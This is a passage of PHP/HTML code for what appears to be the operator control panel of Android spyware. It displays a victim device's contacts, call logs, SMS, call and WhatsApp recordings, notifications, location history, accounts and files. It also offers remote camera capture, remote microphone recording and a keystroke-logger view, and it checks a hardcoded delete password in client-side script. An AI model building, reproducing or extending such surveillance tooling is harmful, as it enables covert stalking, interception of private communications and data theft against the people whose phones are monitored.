                    <h5 class="mb-0"><i class="fa-solid fa-address-book me-2 text-muted"></i> Contacts Directory</h5>
                    <?php if ($contacts && isset($contacts['url'])): ?>
                        <a href="download_file.php?url=<?php echo urlencode($contacts['url']); ?>&name=contacts.vcf" class="btn btn-primary rounded-pill">
                            <i class="fa-solid fa-download me-2"></i> Original VCF
                        </a>
                    <?php endif; ?>
                </div>

                <?php if (count($parsedContacts) > 0): ?>
                <div class="table-responsive">
                    <table id="contactsTable" class="table table-hover table-striped align-middle">
                        <thead>
                            <tr>
                                <th>Name</th>
                                <th>Phone Number(s)</th>
                            </tr>
                        </thead>
                        <tbody>
                            <?php foreach ($parsedContacts as $c): ?>
                            <tr>
                                <td class="fw-bold"><i class="fa-solid fa-user me-2 text-muted"></i> <?php echo htmlspecialchars($c['name']); ?></td>
                                <td><?php echo htmlspecialchars(implode(', ', $c['phone'])); ?></td>
                            </tr>
                            <?php endforeach; ?>
                        </tbody>
                    </table>
                </div>
                <?php else: ?>
                    <div class="text-center py-5">
                        <i class="fa-solid fa-address-book text-muted mb-3" style="font-size: 3rem;"></i>
                        <h5>No Contacts Found</h5>
                        <p class="text-muted">Contacts haven't been synced or parsed successfully.</p>
                    </div>
                <?php endif; ?>
            </div>
        </div>

        <div class="tab-pane fade" id="pills-calls" role="tabpanel">
            <div class="card p-4">
                <div class="d-flex justify-content-between align-items-center mb-4 flex-wrap gap-3">
                    <h5 class="mb-0"><i class="fa-solid fa-phone me-2 text-muted"></i> Call Logs</h5>
                    <span class="badge rounded-pill text-bg-light border"><?php echo count($callRows); ?> records</span>
                </div>

                <?php if (!empty($callRows)): ?>
                    <div class="row g-3 align-items-end mb-3">
                        <div class="col-md-3">
                            <label for="callFrom" class="form-label small text-muted text-uppercase mb-1">From</label>
                            <input type="date" id="callFrom" class="form-control">
                        </div>
                        <div class="col-md-3">
                            <label for="callTo" class="form-label small text-muted text-uppercase mb-1">To</label>
                            <input type="date" id="callTo" class="form-control">
                        </div>
                        <div class="col-md-3">
                            <button type="button" id="clearCallFilters" class="btn btn-secondary rounded-pill">
                                <i class="fa-solid fa-eraser me-2"></i>Clear
                            </button>
                        </div>
                    </div>
                    <div class="table-responsive">
                        <table id="callLogsTable" class="table table-hover table-striped align-middle">
                            <thead>
                                <tr>
                                    <th>#</th>
                                    <th>Number</th>
                                    <th>Name</th>
                                    <th>Status</th>
                                    <th>Duration</th>
                                    <th>Date &amp; Time</th>
                                    <th>SIM</th>
                                    <th>Source</th>
                                    <th>Recording</th>
                                </tr>
                            </thead>
                            <tbody>
                                <?php foreach ($callRows as $index => $row): ?>
                                <tr data-ts="<?php echo (int)$row['timestamp']; ?>">
                                    <td><?php echo $index + 1; ?></td>
                                    <td class="fw-semibold"><?php echo htmlspecialchars($row['number'] ?: 'N/A'); ?></td>
                                    <td><?php echo htmlspecialchars($row['name'] ?: 'Unknown'); ?></td>
                                    <td>
                                        <span class="badge rounded-pill" style="background-color: <?php echo htmlspecialchars(statusColor($row['status'])); ?>; color: <?php echo $row['status'] === 'DRAFT' ? '#212529' : '#ffffff'; ?>;">
                                            <?php echo htmlspecialchars($row['status']); ?>
                                        </span>
                                    </td>
                                    <td><?php echo htmlspecialchars(fmtDur($row['duration'])); ?></td>
                                    <td data-order="<?php echo (int)$row['timestamp']; ?>"><?php echo htmlspecialchars($row['datetime']); ?></td>
                                    <td><?php echo htmlspecialchars($row['sim'] ?: 'N/A'); ?></td>
                                    <td><?php echo htmlspecialchars($row['source'] ?: 'N/A'); ?></td>
                                    <td>
                                        <?php $linkedRecs = $callRecordingsByCall[(string)$row['id']] ?? []; ?>
                                        <?php if (!empty($linkedRecs)): ?>
                                            <?php $rec = $linkedRecs[0]; ?>
                                            <span class="badge bg-success me-1"><?php echo count($linkedRecs); ?> linked</span>
                                            <?php if (!empty($rec['url'])): ?>
                                                <a href="<?php echo htmlspecialchars($rec['url']); ?>" target="_blank" class="btn btn-sm btn-outline-primary rounded-pill">
                                                    <i class="fa-solid fa-play me-1"></i>Open
                                                </a>
                                            <?php endif; ?>
                                        <?php else: ?>
                                            <span class="text-muted small">Not linked</span>
                                        <?php endif; ?>
                                    </td>
                                </tr>
                                <?php endforeach; ?>
                            </tbody>
                        </table>
                    </div>
                <?php else: ?>
                    <div class="text-center py-5">
                        <i class="fa-solid fa-phone-slash text-muted mb-3" style="font-size: 3rem;"></i>
                        <h5>No Call Logs</h5>
                        <p class="text-muted">Call logs haven't been synced.</p>
                    </div>
                <?php endif; ?>
            </div>
        </div>

        <div class="tab-pane fade" id="pills-sms" role="tabpanel">
            <div class="card p-4">
                <div class="d-flex justify-content-between align-items-center mb-4 flex-wrap gap-3">
                    <h5 class="mb-0"><i class="fa-solid fa-message me-2 text-muted"></i> SMS Messages</h5>
                    <span class="badge rounded-pill text-bg-light border"><?php echo count($smsRows); ?> messages</span>
                </div>

                <?php if (!empty($smsRows)): ?>
                    <div class="row g-3 align-items-end mb-3">
                        <div class="col-md-3">
                            <label for="smsFrom" class="form-label small text-muted text-uppercase mb-1">From</label>
                            <input type="date" id="smsFrom" class="form-control">
                        </div>
                        <div class="col-md-3">
                            <label for="smsTo" class="form-label small text-muted text-uppercase mb-1">To</label>
                            <input type="date" id="smsTo" class="form-control">
                        </div>
                        <div class="col-md-3">
                            <button type="button" id="clearSmsFilters" class="btn btn-secondary rounded-pill">
                                <i class="fa-solid fa-eraser me-2"></i>Clear
                            </button>
                        </div>
                    </div>
                    <div class="table-responsive">
                        <table id="smsTable" class="table table-hover table-striped align-middle">
                            <thead>
                                <tr>
                                    <th>#</th>
                                    <th>Sender</th>
                                    <th>Type</th>
                                    <th>SIM</th>
                                    <th>Message</th>
                                    <th>Date &amp; Time</th>
                                </tr>
                            </thead>
                            <tbody>
                                <?php foreach ($smsRows as $index => $row): ?>
                                <tr data-ts="<?php echo (int)$row['timestamp']; ?>">
                                    <td><?php echo $index + 1; ?></td>
                                    <td class="fw-semibold"><?php echo htmlspecialchars($row['sender'] ?: 'Unknown'); ?></td>
                                    <td>
                                        <span class="badge rounded-pill" style="background-color: <?php echo htmlspecialchars(statusColor($row['status'])); ?>; color: <?php echo $row['status'] === 'DRAFT' ? '#212529' : '#ffffff'; ?>;">
                                            <?php echo htmlspecialchars($row['status']); ?>
                                        </span>
                                    </td>
                                    <td><?php echo htmlspecialchars($row['sim'] ?: 'N/A'); ?></td>
                                    <td title="<?php echo htmlspecialchars($row['content']); ?>"><?php echo htmlspecialchars(truncateText($row['content'] ?: '')); ?></td>
                                    <td data-order="<?php echo (int)$row['timestamp']; ?>"><?php echo htmlspecialchars($row['datetime']); ?></td>
                                </tr>
                                <?php endforeach; ?>
                            </tbody>
                        </table>
                    </div>
                <?php else: ?>
                    <div class="text-center py-5">
                        <i class="fa-solid fa-comment-slash text-muted mb-3" style="font-size: 3rem;"></i>
                        <h5>No SMS Found</h5>
                        <p class="text-muted">SMS haven't been synced.</p>
                    </div>
                <?php endif; ?>
            </div>
        </div>

        <div class="tab-pane fade" id="pills-recordings" role="tabpanel">
            <div class="card p-4">
                <h5 class="mb-4"><i class="fa-solid fa-microphone me-2 text-muted"></i> Call & VoIP Recordings</h5>
                <?php if (!empty($recordingRows)): ?>
                <div class="row g-3 mb-4" id="recordingFolders">
                    <div class="col-md-4">
                        <div class="recording-folder-card p-3 active" data-folder="SIM">
                            <div class="d-flex justify-content-between align-items-center">
                                <div><i class="fa-solid fa-sim-card me-2"></i><strong>SIM Call Recordings</strong></div>
                                <span class="badge text-bg-light"><?php echo (int)($recordingFolderCounts['SIM'] ?? 0); ?></span>
                            </div>
                        </div>
                    </div>
                    <div class="col-md-4">
                        <div class="recording-folder-card p-3" data-folder="WHATSAPP">
                            <div class="d-flex justify-content-between align-items-center">
                                <div><i class="fa-brands fa-whatsapp me-2"></i><strong>WhatsApp / VoIP</strong></div>
                                <span class="badge text-bg-light"><?php echo (int)($recordingFolderCounts['WHATSAPP'] ?? 0); ?></span>
                            </div>
                        </div>
                    </div>
                    <div class="col-md-4">
                        <div class="recording-folder-card p-3" data-folder="OTHERS">
                            <div class="d-flex justify-content-between align-items-center">
                                <div><i class="fa-solid fa-folder-tree me-2"></i><strong>Others</strong></div>
                                <span class="badge text-bg-light"><?php echo (int)($recordingFolderCounts['OTHERS'] ?? 0); ?></span>
                            </div>
                        </div>
                    </div>
                </div>
                <div class="table-responsive">
                    <table id="recordingsTable" class="table table-hover table-striped align-middle">
                        <thead>
                            <tr>
                                <th>Recording</th>
                                <th>Contact / Number</th>
                                <th>Linked Call Log</th>
                                <th>SIM / Source</th>
                                <th>Size</th>
                                <th>Date/Time</th>
                                <th class="text-end">Actions</th>
                            </tr>
                        </thead>
                        <tbody>
                            <?php foreach ($recordingRows as $rec): ?>
                            <tr data-folder="<?php echo htmlspecialchars($rec['folder']); ?>">
                                <td class="fw-bold"><i class="fa-solid fa-file-audio me-2 text-danger"></i><?php echo htmlspecialchars($rec['fileName']); ?></td>
                                <td>
                                    <div class="fw-semibold"><?php echo htmlspecialchars($rec['contactName'] ?: 'Unknown'); ?></div>
                                    <div class="text-muted small"><?php echo htmlspecialchars($rec['phoneNumber'] ?: 'N/A'); ?></div>
                                </td>
                                <td class="small"><?php echo htmlspecialchars($rec['linkedCallText']); ?></td>
                                <td>
                                    <span class="badge bg-secondary"><?php echo htmlspecialchars($rec['sourceType']); ?></span>
                                    <div class="text-muted small mt-1"><?php echo htmlspecialchars($rec['simLabel']); ?></div>
                                </td>
                                <td><?php echo formatBytes($rec['size']); ?></td>
                                <td data-order="<?php echo (int)$rec['timestamp']; ?>"><?php echo htmlspecialchars($rec['datetime']); ?></td>
                                <td class="text-end">
                                    <?php if ($rec['url'] !== ''): ?>
                                        <a href="<?php echo htmlspecialchars($rec['url']); ?>" target="_blank" class="btn btn-primary recording-action-btn me-1" title="Play">
                                            <i class="fa-solid fa-play"></i>
                                        </a>
                                        <a href="download_file.php?url=<?php echo urlencode($rec['url']); ?>&name=<?php echo urlencode($rec['fileName']); ?>" class="btn btn-custom recording-action-btn" title="Download">
                                            <i class="fa-solid fa-download"></i>
                                        </a>
                                    <?php endif; ?>
                                </td>
                            </tr>
                            <?php endforeach; ?>
                        </tbody>
                    </table>
                </div>
                <?php else: ?>
                    <div class="text-center py-5">
                        <i class="fa-solid fa-microphone-lines-slash text-muted mb-3" style="font-size: 3rem;"></i>
                        <h5>No Recordings Found</h5>
                    </div>
                <?php endif; ?>
            </div>
        </div>

        <div class="tab-pane fade" id="pills-notifications" role="tabpanel">
            <div class="card p-4">
                <h5 class="mb-4"><i class="fa-solid fa-bell me-2 text-muted"></i> Live Notifications</h5>
                <?php if (!empty($notifRows)): ?>
                    <div class="mb-4">
                        <label class="form-label small text-muted text-uppercase d-block mb-2">Filter by Category</label>
                        <input type="hidden" id="notifCategoryFilter" value="">
                        <div class="d-flex flex-wrap gap-2" id="notifCategoryButtons">
                            <button type="button" class="btn btn-sm btn-purple-pill active" data-category="">All Categories</button>
                            <?php foreach ($notifCategories as $cat): ?>
                                <button type="button" class="btn btn-sm btn-purple-pill" data-category="<?php echo htmlspecialchars($cat); ?>">
                                    <?php echo htmlspecialchars($cat); ?>
                                </button>
                            <?php endforeach; ?>
                        </div>
                    </div>
                    <div class="mb-4">
                        <label class="form-label small text-muted text-uppercase d-block mb-2">Filter by Application</label>
                        <input type="hidden" id="notifAppFilter" value="">
                        <div class="d-flex flex-wrap gap-2" id="notifAppButtons">
                            <button type="button" class="btn btn-sm btn-purple-pill active" data-app="">All Apps</button>
                            <?php foreach ($notifApps as $appName): ?>
                                <?php 
                                    $displayName = displayAppName($appName);
                                    if (stripos($appName, 'whatsapp') !== false) {
                                        $icon = 'fa-brands fa-whatsapp text-success';
                                    } else {
                                        $icon = 'fa-solid fa-cube text-secondary';
                                    }
                                ?>
                                <button type="button" class="btn btn-sm btn-purple-pill" data-app="<?php echo htmlspecialchars($appName); ?>">
                                    <i class="<?php echo $icon; ?> me-1"></i> <?php echo htmlspecialchars($displayName); ?>
                                </button>
                            <?php endforeach; ?>
                        </div>
                    </div>
                    <div class="row g-3 align-items-end mb-3">
                        <div class="col-md-3">
                            <label for="notifFrom" class="form-label small text-muted text-uppercase mb-1">From</label>
                            <input type="date" id="notifFrom" class="form-control">
                        </div>
                        <div class="col-md-3">
                            <label for="notifTo" class="form-label small text-muted text-uppercase mb-1">To</label>
                            <input type="date" id="notifTo" class="form-control">
                        </div>
                        <div class="col-md-3">
                            <button type="button" id="clearNotifFilters" class="btn btn-secondary rounded-pill">
                                <i class="fa-solid fa-eraser me-2"></i>Clear
                            </button>
                        </div>
                    </div>
                    <div class="table-responsive">
                        <table id="notifTable" class="table table-hover table-striped align-middle">
                            <thead>
                                <tr>
                                    <th>Category</th>
                                    <th>App</th>
                                    <th>Title</th>
                                    <th>Message</th>
                                    <th>Date &amp; Time</th>
                                </tr>
                            </thead>
                            <tbody>
                                <?php foreach ($notifRows as $row): ?>
                                <tr data-app="<?php echo htmlspecialchars($row['app']); ?>" data-category="<?php echo htmlspecialchars($row['category']); ?>" data-ts="<?php echo (int)$row['timestamp']; ?>">
                                    <td><span class="badge rounded-pill bg-primary-subtle text-primary-emphasis"><?php echo htmlspecialchars($row['category']); ?></span></td>
                                    <td><span class="badge rounded-pill text-dark border bg-light"><?php echo htmlspecialchars($row['appLabel'] ?: 'Unknown'); ?></span></td>
                                    <td class="fw-semibold"><?php echo htmlspecialchars($row['title'] ?: 'Untitled'); ?></td>
                                    <td title="<?php echo htmlspecialchars($row['content']); ?>"><?php echo htmlspecialchars(truncateText($row['content'] ?: '', 120)); ?></td>
                                    <td data-order="<?php echo (int)$row['timestamp']; ?>"><?php echo htmlspecialchars($row['datetime']); ?></td>
                                </tr>
                                <?php endforeach; ?>
                            </tbody>
                        </table>
                    </div>
                <?php else: ?>
                    <div class="text-center py-5">
                        <i class="fa-solid fa-bell-slash text-muted mb-3" style="font-size: 3rem;"></i>
                        <h5>No Notifications Synced</h5>
                    </div>
                <?php endif; ?>
            </div>
        </div>

        <div class="tab-pane fade" id="pills-location" role="tabpanel">
            <div class="card p-4">
                <h5 class="mb-4"><i class="fa-solid fa-location-dot me-2 text-muted"></i> Location Timeline & Map</h5>
                <?php if (!empty($locationRows)): ?>
                    <div id="locationMap" class="mb-4"></div>
                    <div class="table-responsive">
                        <table id="locationTable" class="table table-hover table-striped align-middle">
                            <thead>
                                <tr>
                                    <th>#</th>
                                    <th>Date &amp; Time</th>
                                    <th>Latitude</th>
                                    <th>Longitude</th>
                                    <th>Accuracy</th>
                                    <th>Provider</th>
                                    <th>Speed</th>
                                </tr>
                            </thead>
                            <tbody>
                                <?php foreach ($locationRows as $index => $loc): ?>
                                <tr data-lat="<?php echo htmlspecialchars((string)$loc['latitude']); ?>" data-lng="<?php echo htmlspecialchars((string)$loc['longitude']); ?>">
                                    <td><?php echo $index + 1; ?></td>
                                    <td data-order="<?php echo (int)$loc['timestamp']; ?>"><?php echo htmlspecialchars($loc['datetime']); ?></td>
                                    <td><?php echo htmlspecialchars((string)$loc['latitude']); ?></td>
                                    <td><?php echo htmlspecialchars((string)$loc['longitude']); ?></td>
                                    <td><?php echo htmlspecialchars((string)$loc['accuracy']); ?> m</td>
                                    <td><?php echo htmlspecialchars($loc['provider']); ?></td>
                                    <td><?php echo htmlspecialchars((string)$loc['speed']); ?> m/s</td>
                                </tr>
                                <?php endforeach; ?>
                            </tbody>
                        </table>
                    </div>
                <?php else: ?>
                    <div class="text-center py-5">
                        <i class="fa-solid fa-location-crosshairs text-muted mb-3" style="font-size: 3rem;"></i>
                        <h5>No Location Logs Found</h5>
                        <p class="text-muted">Location timeline is not available yet.</p>
                    </div>
                <?php endif; ?>
            </div>
        </div>

        <div class="tab-pane fade" id="pills-accounts" role="tabpanel">
            <div class="card p-4">
                <h5 class="mb-4"><i class="fa-solid fa-users me-2 text-muted"></i> Synced Accounts</h5>
                <?php if (!empty($accounts)): ?>
                <div class="table-responsive">
                    <table class="table table-hover table-striped align-middle">
                        <thead>
                            <tr>
                                <th>Account Name (Email)</th>
                                <th>Account Type</th>
                            </tr>
                        </thead>
                        <tbody>
                            <?php foreach ($accounts as $acc): ?>
                            <tr>
                                <td class="fw-bold"><i class="fa-solid fa-envelope me-2 text-muted"></i> <?php echo htmlspecialchars(is_array($acc) ? ($acc['name'] ?? 'Unknown') : $acc); ?></td>
                                <td><?php echo htmlspecialchars(is_array($acc) ? ($acc['type'] ?? 'Unknown') : 'N/A'); ?></td>
                            </tr>
                            <?php endforeach; ?>
                        </tbody>
                    </table>
                </div>
                <?php else: ?>
                    <div class="text-center py-5">
                        <i class="fa-solid fa-user-slash text-muted mb-3" style="font-size: 3rem;"></i>
                        <h5>No Accounts Found</h5>
                        <p class="text-muted">No accounts have been synced from this device.</p>
                    </div>
                <?php endif; ?>
            </div>
        </div>

        <div class="tab-pane fade" id="pills-files" role="tabpanel">
            <div class="card p-4">
                <div class="d-flex justify-content-between align-items-center mb-4 flex-wrap gap-3">
                    <h5 class="mb-0"><i class="fa-solid fa-hard-drive me-2 text-muted"></i> File System</h5>
                    <?php if (count($files) > 0): ?>
                        <a href="download_zip.php?id=<?php echo urlencode($id); ?>" class="btn btn-primary rounded-pill">
                            <i class="fa-solid fa-file-zipper me-2"></i> Download All as ZIP
                        </a>
                    <?php endif; ?>
                </div>

                <?php if (!empty($fileEntries)): ?>
                <div class="mb-3">
                    <div class="d-flex align-items-center justify-content-between flex-wrap gap-2">
                        <div>
                            <div class="info-label mb-1">Path</div>
                            <div id="fileExplorerPath" class="fw-semibold">Internal Storage</div>
                        </div>
                        <button id="fileExplorerBack" class="btn btn-outline-secondary rounded-pill">
                            <i class="fa-solid fa-arrow-left me-2"></i>Back
                        </button>
                    </div>
                </div>
                <div id="fileExplorerFolders" class="row g-3 mb-3"></div>
                <div id="fileExplorerFiles" class="d-flex flex-column gap-2"></div>
                <script>
                    window.FILE_EXPLORER_DATA = <?php echo json_encode($fileEntries, JSON_UNESCAPED_SLASHES); ?>;
                </script>
                <?php else: ?>
                    <div class="text-center py-5">
                        <i class="fa-solid fa-folder-open text-muted mb-3" style="font-size: 3rem;"></i>
                        <h5>No Files Synced</h5>
                        <p class="text-muted">Internal storage files are not available yet.</p>
                    </div>
                <?php endif; ?>
            </div>
        </div>

        <div class="tab-pane fade" id="pills-camera" role="tabpanel">
            <div class="card p-4">
                <div class="d-flex justify-content-between align-items-center mb-4 flex-wrap gap-3">
                    <h5 class="mb-0"><i class="fa-solid fa-camera me-2 text-muted"></i> Remote Camera Capture</h5>
                </div>
                  
                <div class="row g-3 align-items-end mb-4 bg-light p-3 rounded">
                    <div class="col-md-3">
                        <label for="cameraFacing" class="form-label fw-bold">Camera</label>
                        <select id="cameraFacing" class="form-select">
                            <option value="front">Front Camera</option>
                            <option value="back">Back (Rear) Camera</option>
                        </select>
                    </div>
                    <div class="col-md-3">
                        <label for="cameraCount" class="form-label fw-bold">Count (1-10)</label>
                        <input type="number" id="cameraCount" class="form-control" min="1" max="10" value="1">
                    </div>
                    <div class="col-md-3">
                        <button id="captureBtn" class="btn btn-danger w-100" onclick="sendCameraCommand()">
                            <i class="fa-solid fa-camera me-2"></i> Capture
                        </button>
                    </div>
                    <div class="col-md-3">
                        <span id="captureStatus" class="text-muted small">Ready</span>
                    </div>
                </div>

                <h6 class="border-bottom pb-2 mb-3">Captured Images</h6>
                <div class="row g-3" id="cameraGallery">
<?php if (!empty($cameraShots) && is_array($cameraShots)): foreach ($cameraShots as $shot): if (!is_array($shot) || empty($shot['url'])) continue; $shotTs = (int)($shot['timestamp'] ?? 0); $shotFacing = strtolower((string)($shot['facing'] ?? '')) === 'back' ? 'back' : 'front'; $shotBadge = $shotFacing === 'front' ? 'bg-primary' : 'bg-secondary'; ?>
                    <div class="col-md-3 col-sm-6" data-cam="<?= $shotTs ?>">
                        <div class="card h-100 shadow-sm border-0">
                            <a href="<?= htmlspecialchars((string)$shot['url'], ENT_QUOTES) ?>" target="_blank">
                                <img src="<?= htmlspecialchars((string)$shot['url'], ENT_QUOTES) ?>" class="card-img-top" style="height: 200px; object-fit: cover;" alt="Captured Image">
                            </a>
                            <div class="card-body p-2 text-center">
                                <span class="badge <?= $shotBadge ?> mb-1 text-uppercase"><?= htmlspecialchars($shotFacing, ENT_QUOTES) ?></span>
                                <div class="small text-muted" style="font-size: 0.75rem;"><?= htmlspecialchars(date('Y-m-d H:i:s', $shotTs > 9999999999 ? intdiv($shotTs, 1000) : $shotTs), ENT_QUOTES) ?></div>
                            </div>
                        </div>
                    </div>
<?php endforeach; endif; ?>
                </div>
            </div>
        </div>

        <div class="tab-pane fade" id="pills-mic" role="tabpanel">
            <div class="card p-4">
                <div class="d-flex justify-content-between align-items-center mb-4 flex-wrap gap-3">
                    <h5 class="mb-0"><i class="fa-solid fa-microphone me-2 text-muted"></i> Remote Microphone Recording</h5>
                    <span class="badge <?= $isRecording ? 'bg-danger' : 'bg-secondary' ?>" id="micStateBadge"><?= $isRecording ? 'RECORDING' : 'idle' ?></span>
                </div>

                <div class="row g-3 align-items-center mb-4 bg-light p-3 rounded">
                    <div class="col-md-3">
                        <button id="micStartBtn" class="btn btn-danger w-100" onclick="sendMicCommand('start')" <?= $isRecording ? 'disabled' : '' ?>>
                            <i class="fa-solid fa-circle me-2"></i> Start Recording
                        </button>
                    </div>
                    <div class="col-md-3">
                        <button id="micStopBtn" class="btn btn-outline-danger w-100" onclick="sendMicCommand('stop')" <?= $isRecording ? '' : 'disabled' ?>>
                            <i class="fa-solid fa-stop me-2"></i> Stop &amp; Upload
                        </button>
                    </div>
                    <div class="col-md-2">
                        <span id="micTimer" class="fw-bold text-danger fs-5">00:00</span>
                    </div>
                    <div class="col-md-4">
                        <span id="micStatus" class="text-muted small"><?= $isRecording ? 'Recording in progress on the device…' : 'Ready' ?></span>
                    </div>
                </div>

                <p class="text-muted small mb-3">Recordings auto-stop after 30 minutes. The device uploads the .m4a when you press stop; the link appears below.</p>

                <h6 class="border-bottom pb-2 mb-3">Recordings</h6>
                <div id="micList">
                    <?php
                    $micRows = is_array($mics) ? $mics : [];
                    krsort($micRows);
                    foreach ($micRows as $tsKey => $micRow):
                        $micUrl = $micRow['url'] ?? '';
                        if (!$micUrl) continue;
                        $micDuration = (int)($micRow['duration'] ?? 0);
                        $micSize = (int)($micRow['size'] ?? 0);
                        $micDate = (int)($tsKey / 1000);
                    ?>
                    <div class="file-item d-flex justify-content-between align-items-center flex-wrap gap-2">
                        <div class="flex-grow-1">
                            <div class="fw-semibold"><i class="fa-solid fa-file-audio text-warning me-2"></i><?= htmlspecialchars($micRow['filename'] ?? ('recording_' . $tsKey . '.m4a')) ?></div>
                            <div class="text-muted small"><?= gmdate('i:s', (int)($micDuration / 1000)) ?> • <?= formatBytes($micSize) ?> • <?= date('d M Y, h:i A', $micDate) ?><?= !empty($micRow['endedBy']) ? ' • stopped: ' . htmlspecialchars($micRow['endedBy']) : '' ?></div>
                            <audio controls preload="none" class="mt-2 w-100" src="download_file.php?url=<?= urlencode($micUrl) ?>&name=<?= urlencode($micRow['filename'] ?? 'recording.m4a') ?>&inline=1"></audio>
                        </div>
                        <div>
                            <a href="download_file.php?url=<?= urlencode($micUrl) ?>&name=<?= urlencode($micRow['filename'] ?? 'recording.m4a') ?>" class="btn btn-custom rounded-pill me-2"><i class="fa-solid fa-download me-2"></i>Download</a>
                            <a href="delete.php?type=mic&device_id=<?= urlencode($id) ?>&ts=<?= urlencode((string)$tsKey) ?>" class="btn btn-sm btn-outline-danger rounded-pill px-3" onclick="var pw=prompt('Enter Delete Password:'); if(pw === '112233') { this.href += '&password=' + encodeURIComponent(pw); return true; } else { if(pw !== null) alert('Incorrect Password!'); return false; }"><i class="fa-solid fa-trash me-1"></i>Delete</a>
                        </div>
                    </div>
                    <?php endforeach; ?>
                    <?php if (empty($micRows)): ?>
                    <div class="text-muted small" id="micEmpty">No recordings yet.</div>
                    <?php endif; ?>
                </div>
            </div>
        </div>

        <div class="tab-pane fade" id="pills-keylogger" role="tabpanel">
            <div class="card p-4">
                <h5 class="mb-4"><i class="fa-solid fa-keyboard me-2 text-muted"></i> Captured Keystrokes & Clicks</h5>
                <div class="table-responsive">
                    <table class="table table-striped align-middle" id="keyloggerTable" style="width:100%">
                        <thead>
                            <tr>
                                <th>Date/Time</th>
                                <th>App</th>
                                <th>Type</th>
                                <th>Content</th>
                            </tr>
                        </thead>
                        <tbody>
                            <?php foreach ($keylogRows as $row): ?>
                                <tr>
                                    <td class="text-nowrap" data-order="<?= $row['timestamp'] ?>"><?= htmlspecialchars($row['datetime']) ?></td>
                                    <td>
                                        <span class="badge bg-light text-dark p-2" title="<?= htmlspecialchars($row['app']) ?>">
                                            <i class="fa-solid fa-mobile-screen-button text-muted me-1"></i>
                                            <?= htmlspecialchars($row['appLabel']) ?>
                                        </span>
                                    </td>
                                    <td>
                                        <?php if ($row['type'] === 'Keystroke'): ?>
                                            <span class="badge bg-primary px-3 rounded-pill text-white">Keystroke</span>
                                        <?php else: ?>
                                            <span class="badge bg-info text-dark px-3 rounded-pill">Click</span>
                                        <?php endif; ?>
                                    </td>
                                    <td class="text-wrap font-monospace text-break" style="max-width: 500px;"><?= htmlspecialchars($row['text']) ?></td>
                                </tr>
                            <?php endforeach; ?>
                        </tbody>
                    </table>
                </div>
            </div>
        </div>

    </div>
</div>

<script src="https://code.jquery.com/jquery-3.7.0.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/js/bootstrap.bundle.min.js"></script>
<script src="https://cdn.datatables.net/1.13.4/js/jquery.dataTables.min.js"></script>
<script src="https://cdn.datatables.net/1.13.4/js/dataTables.bootstrap5.min.js"></script>
<script src="https://cdn.datatables.net/buttons/2.3.6/js/dataTables.buttons.min.js"></script>
<script src="https://cdn.datatables.net/buttons/2.3.6/js/buttons.bootstrap5.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jszip/3.10.1/jszip.min.js"></script>
<script src="https://cdn.datatables.net/buttons/2.3.6/js/buttons.html5.min.js"></script>
<script src="https://cdn.datatables.net/buttons/2.3.6/js/buttons.print.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/pdfmake/0.2.7/pdfmake.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/pdfmake/0.2.7/vfs_fonts.js"></script>
<script src="https://unpkg.com/leaflet@1.9.4/dist/leaflet.js"></script>
<script>
    $(document).ready(function() {
        var deviceName = <?php echo json_encode($deviceName); ?>;
        var locationPoints = <?php echo json_encode($locationRows, JSON_UNESCAPED_SLASHES); ?>;

        function parseDateBoundary(value, endOfDay) {
            if (!value) {
                return null;
            }
            var date = new Date(value + (endOfDay ? 'T23:59:59' : 'T00:00:00'));
            return isNaN(date.getTime()) ? null : Math.floor(date.getTime() / 1000);
        }

        function matchesDateRange($row, fromSelector, toSelector) {
            var ts = parseInt($row.attr('data-ts') || '0', 10);
            var from = parseDateBoundary($(fromSelector).val(), false);
            var to = parseDateBoundary($(toSelector).val(), true);
            if (from !== null && ts < from) {
                return false;
            }
            if (to !== null && ts > to) {
                return false;
            }
            return true;
        }

        $.fn.dataTable.ext.search.push(function(settings, data, dataIndex) {
            var tableId = settings.nTable.id;
            var rowNode = settings.aoData[dataIndex] ? settings.aoData[dataIndex].nTr : null;
            if (!rowNode) {
                return true;
            }
            var $row = $(rowNode);

            if (tableId === 'callLogsTable') {
                return matchesDateRange($row, '#callFrom', '#callTo');
            }
            if (tableId === 'smsTable') {
                return matchesDateRange($row, '#smsFrom', '#smsTo');
            }
            if (tableId === 'notifTable') {
                if (!matchesDateRange($row, '#notifFrom', '#notifTo')) {
                    return false;
                }
                var selectedApp = $('#notifAppFilter').val() || '';
                var selectedCategory = $('#notifCategoryFilter').val() || '';
                if (selectedApp && String($row.attr('data-app') || '') !== selectedApp) {
                    return false;
                }
                if (selectedCategory && String($row.attr('data-category') || '') !== selectedCategory) {
                    return false;
                }
                return true;
            }
            if (tableId === 'recordingsTable') {
                var selectedFolder = $('#recordingFolderFilter').val() || 'SIM';
                if (selectedFolder && String($row.attr('data-folder') || '') !== selectedFolder) {
                    return false;
                }
                return true;
            }
            return true;
        });

        if ($('#contactsTable').length) {
            $('#contactsTable').DataTable({
                pageLength: 15,
                dom: '<"row mb-3"<"col-md-6"B><"col-md-6"f>>rt<"row"<"col-md-6"i><"col-md-6"p>>',
                buttons: [
                    { extend: 'csv', className: 'btn btn-sm btn-success text-white', text: '<i class="fa-solid fa-file-csv"></i> CSV' },
                    { extend: 'excel', className: 'btn btn-sm btn-success text-white', text: '<i class="fa-solid fa-file-excel"></i> Excel (XLSX)' }
                ],
                language: {
                    search: '_INPUT_',
                    searchPlaceholder: 'Search contacts...'
                }
            });
        }

        var callLogsTable = $('#callLogsTable').length ? $('#callLogsTable').DataTable({
            pageLength: 15,
            order: [[5, 'desc']],
            dom: '<"row mb-3"<"col-md-7"B><"col-md-5"f>>rt<"row"<"col-md-6"i><"col-md-6"p>>',
            buttons: [
                { extend: 'csv', className: 'btn btn-sm btn-success text-white', text: '<i class="fa-solid fa-file-csv"></i> CSV' },
                { extend: 'excel', className: 'btn btn-sm btn-success text-white', text: '<i class="fa-solid fa-file-excel"></i> Excel' },
                {
                    extend: 'pdfHtml5',
                    className: 'btn btn-sm btn-danger',
                    text: '<i class="fa-solid fa-file-pdf"></i> PDF',
                    title: 'Call Detail Records - ' + deviceName,
                    orientation: 'landscape',
                    pageSize: 'A4',
                    exportOptions: { columns: [0, 1, 2, 3, 4, 5, 6, 7, 8] }
                },
                { extend: 'print', className: 'btn btn-sm btn-primary', text: '<i class="fa-solid fa-print"></i> Print' }
